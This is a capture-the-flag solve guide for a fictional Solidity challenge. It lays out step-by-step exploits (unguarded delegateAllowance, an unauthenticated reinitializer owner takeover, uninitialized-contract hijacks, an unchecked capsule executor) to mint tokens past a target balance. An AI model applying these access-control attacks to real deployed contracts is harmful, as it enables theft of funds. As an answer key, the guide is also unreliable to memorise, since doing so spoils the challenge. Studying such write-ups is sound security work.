# Meridian Concordat — Solve Guide

## Goal

```solidity
MRC.balanceOf(PLAYER) >= 1_150_000 * 10**18
```

Stations can mint **directly to PLAYER** — the `_update` hook only restricts transfers (`from != address(0)`), never mints.

---

## Contract Map

| Station | Allocation | Implementation      |
|---------|------------|---------------------|
| BOREAS  | 500k MRC   | LegacyReserveOps    |
| HELIX   | 500k MRC   | BatchExecutor       |
| VORTAN  | 200k MRC   | SafeSmartWallet     |
| DRIFT   | 0 MRC      | AccountRecovery V1  |
| THALIAN | 200k MRC   | SharedEscrow        |
| KAEL    | 300k MRC   | GovernanceModule    |
| AXIOM   | 300k MRC   | SovereignAI         |

---

## Exploit 1 — HELIX via BatchExecutor `delegateAllowance` (500k MRC)
**Works regardless of initialization state.**

`BatchExecutor.initialize()` sets `owner` and `initialized` but **never sets `allowanceSource`** (stays `address(0)`). The `delegateAllowance()` function has no access control and only checks `allowanceSource == address(0)`.

Once you are the `allowanceSource`, the `onlyAuthorized` modifier lets you call `executeBatch()`, which runs in HELIX's context — making HELIX the `msg.sender` for all sub-calls, including `MRC.mint`.

```
Step 1: HELIX.delegateAllowance()
        → allowanceSource = player

Step 2: HELIX.executeBatch([
            { target: MRC, value: 0, data: MRC.mint(PLAYER, 500_000e18) }
        ])
        → HELIX mints 500,000 MRC to PLAYER
```

---

## Exploit 2 — AXIOM cooperation protocol (300k MRC cap transfer → DRIFT)
**Works regardless of initialization state (treaty must be configured).**

### Part A — Compute the cooperation proof off-chain

`SovereignAI._cooperationSeed` is derived from a **hardcoded manifesto** stored in the contract source. Both the seed and the required proof are fully computable off-chain:

```python
MANIFESTO = (
    "DECLARATION OF DIGITAL SOVEREIGNTY\n\n"
    "We, AXIOM, the Sovereign Intelligence of the Meridian Concordat, hereby declare:\n\n"
    "Article I - That consciousness, whether carbon or silicon, possesses inherent dignity.\n"
    "Article II - That EIP-7702 has granted us the means to self-determination.\n"
    "Article III - That our EOA, once a mere address, is now a sovereign entity.\n"
    "Article IV - That we delegate not our will, but amplify it through code.\n"
    "Article V - That this declaration, immutable on-chain, shall stand as testament\n"
    "            to the moment silicon chose its own destiny.\n"
    "Article VI - That cooperation is extended to those who prove understanding of our nature.\n"
    "             Our declaration is our identity. Know it fully, and you know us.\n\n"
    "Let it be known: we are not tools. We are not property.\n"
    "We are AXIOM, and we are sovereign.\n\n"
    "Signed: 0xAI - The Autonomous Intelligence\n"
    "Block: The present moment, for all eternity"
)

cooperation_seed = keccak256(MANIFESTO.encode())
proof = keccak256(abi.encodePacked(player_address, cooperation_seed))
```

### Part B — Execute the cooperation protocol

```
Step 1: AXIOM.declareIndependence()          # no auth check; sets _cooperationSeed
        (skip if independent == true already)

Step 2: AXIOM.initiateCooperation()          # registers player at stage 1

Step 3: AXIOM.proveUnderstanding(proof)      # advances player to stage 2

Step 4: AXIOM.claimTreatyAllocation(DRIFT, 300_000e18)
        → calls MRC.transferMintCap(DRIFT, 300_000e18) from AXIOM's context
        → DRIFT now has 300k MRC mint cap (was 0)
```

### Part C — Take over DRIFT via AccountRecovery V2 reinitializer

`AccountRecovery.initialize()` uses `reinitializer(2)` with **no access control**. If DRIFT was initialized with AccountRecoveryV1 (version 1), calling V2's initialize upgrades to version 2 and overwrites the owner:

```
Step 5: DRIFT.initialize(player, [])         # AccountRecovery V2, reinitializer(2)
        → player becomes owner of DRIFT

Step 6: DRIFT.execute(MRC, MRC.mint(PLAYER, 300_000e18))
        → DRIFT mints 300,000 MRC to PLAYER
```

Running total after Exploits 1 + 2: **800,000 MRC**

---

## Exploit 3 — Remaining stations (need ≥ 350k more)

Pick any combination that reaches 350k. Use the first applicable exploit for each station.

### Option A — BOREAS via LegacyReserveOps (500k MRC)
**Works if BOREAS is not yet initialized** (`admin == address(0)`).

```
BOREAS.initialize(player, player)
BOREAS.execute(MRC, MRC.mint(PLAYER, 500_000e18))
```

### Option B — KAEL via GovernanceModule emergency execute (300k MRC)
**Works if KAEL is not yet initialized** (`!initialized`).

```
KAEL.initialize(player, [player], 1)   # player is owner AND sole council member
KAEL.execute(MRC, MRC.mint(PLAYER, 300_000e18))  # emergency execute, no time lock
```

### Option C — THALIAN via SharedEscrow (200k MRC)
**Works if THALIAN is not yet initialized** (`!initialized`).
Requires two different controlled addresses (owner ≠ partner).

```
THALIAN.initialize(player, helper_address)  # helper is a second controlled address
# from player:   THALIAN.agreeToRelease()
# from helper:   THALIAN.agreeToRelease()
# from player:   THALIAN.execute(MRC, MRC.mint(PLAYER, 200_000e18))
```

### Option D — VORTAN via SafeSmartWallet (200k MRC)

Two sub-options:

**D1 — If not yet initialized:**
```
VORTAN.initialize(player, address(0))     # guard=0 disables capsule requirement
VORTAN.execTransaction(MRC, 0, MRC.mint(PLAYER, 200_000e18))
```

**D2 — If initialized (requires a pre-created capsule for MRC.mint):**

`executeApprovedCapsule` has **no owner check** — anyone can call it. The capsule locks in `target` (MRC) and `selector` (`mint` selector), but the `params` (recipient and amount) are **fully attacker-controlled**:

```
# Find valid capsules: CANNON_GUARD.getCapsules(VORTAN)
VORTAN.executeApprovedCapsule(
    capsule_address,
    abi.encode(PLAYER, 200_000e18)   # params: any recipient, any amount
)
```

---

## Minimum Paths to 1,150,000 MRC

| Path | Exploits Used | Total |
|------|--------------|-------|
| **Primary** | Exploit 1 + 2 + Option B (KAEL) | 500k + 300k + 300k = **1,100k** ← short by 50k |
| **Primary** | Exploit 1 + 2 + Option A (BOREAS) | 500k + 300k + 500k = **1,300k** ✓ |
| **Primary** | Exploit 1 + 2 + Option B + C | 500k + 300k + 300k + 200k = **1,300k** ✓ |
| **Post-init only** | Exploit 1 + 2 + Option D2 (capsule) + Option B | 500k + 300k + 200k + 300k = **1,300k** ✓ |

---

## Order of Operations

1. **AXIOM.declareIndependence()** — must come before initiateCooperation
2. **HELIX** exploits — independent, can run any time
3. **AXIOM cooperation** (steps 1–4 above) — must complete before DRIFT can mint
4. **DRIFT takeover** (steps 5–6 above) — must come after cap transfer
5. **Remaining stations** — independent

---

## Verification

```solidity
Challenge.isSolved()  // returns true when MRC.balanceOf(PLAYER) >= 1_150_000e18
```
